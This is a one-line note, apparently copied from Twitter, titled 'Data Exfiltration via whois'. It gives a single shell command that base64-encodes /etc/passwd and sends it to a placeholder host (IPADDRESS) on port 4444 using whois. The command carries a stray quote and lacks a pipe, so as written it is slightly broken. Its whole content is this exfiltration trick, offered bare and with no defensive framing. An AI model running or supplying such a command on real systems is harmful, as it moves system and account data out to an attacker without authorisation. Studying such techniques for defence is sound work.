Data Exfiltration via whois. 

Quick note taken from twitter



```
whois -h IPADDRESS -p 4444 `'cat /etc/passwd  base64'
```

